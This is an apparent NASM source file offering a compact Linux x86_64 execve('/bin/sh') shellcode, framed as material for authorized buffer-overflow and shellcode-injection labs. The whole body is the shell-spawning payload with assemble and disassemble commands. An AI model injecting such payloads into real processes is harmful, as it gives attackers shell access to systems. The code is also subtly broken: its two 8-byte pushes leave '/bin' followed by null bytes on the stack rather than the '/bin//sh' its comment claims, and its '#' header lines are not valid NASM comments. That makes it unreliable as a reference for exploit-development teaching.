# argus/polyglot/asm/execve_sh.nasm
# ------------------------------------------------------------
# Assembly role in cybersecurity:
#   - Reverse engineering, malware analysis, shellcode writing,
#     vulnerability research
#
# This is a compact Linux x86_64 execve("/bin/sh") shellcode
# (null-free).  Assemble with:
#   nasm -f bin execve_sh.nasm -o execve_sh.bin
#   objdump -d execve_sh.bin
#
# Authorized labs only - for exploit development labs such as
# buffer-overflow / shellcode-injection exercises.
# ------------------------------------------------------------

[BITS 64]
[ORG 0]

global _start

_start:
    ; execve("/bin/sh", NULL, NULL)
    xor     rdx, rdx            ; rdx = 0 (envp)
    push    rdx                 ; push null terminator
    mov     rax, 0x68732f2f     ; "//sh"
    push    rax
    mov     rax, 0x6e69622f     ; "/bin"
    push    rax
    mov     rdi, rsp            ; rdi = pointer to "/bin//sh"
    xor     rsi, rsi            ; rsi = 0 (argv)
    xor     rax, rax            ; rax = 0
    mov     al, 59              ; syscall number: execve
    syscall
